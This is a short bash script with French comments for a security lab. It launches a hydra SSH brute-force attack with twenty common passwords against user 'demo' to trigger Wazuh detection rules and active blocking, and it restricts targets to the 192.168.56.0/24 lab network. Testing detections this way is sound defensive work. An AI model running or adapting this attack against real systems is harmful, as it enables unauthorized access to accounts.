#!/usr/bin/env bash
# Force brute SSH avec hydra : une petite liste de mots de passe courants contre l'utilisateur "demo".
# Attendu dans Wazuh : regles 5710/5760 (echecs), 5712 (force brute), puis reponse active (blocage 60 s).
set -euo pipefail
CIBLE="${1:-192.168.56.21}"
case "$CIBLE" in 192.168.56.*) ;; *) echo "Refus : la cible doit etre dans le reseau du labo 192.168.56.0/24."; exit 1;; esac
LISTE="$(mktemp)"
printf '%s\n' 123456 password azerty qwerty motdepasse admin letmein welcome soleil dragon \
  football iloveyou monkey 111111 abc123 bonjour marseille 000000 passw0rd master > "$LISTE"
hydra -l demo -P "$LISTE" -t 4 -f "ssh://$CIBLE" || true
rm -f "$LISTE"
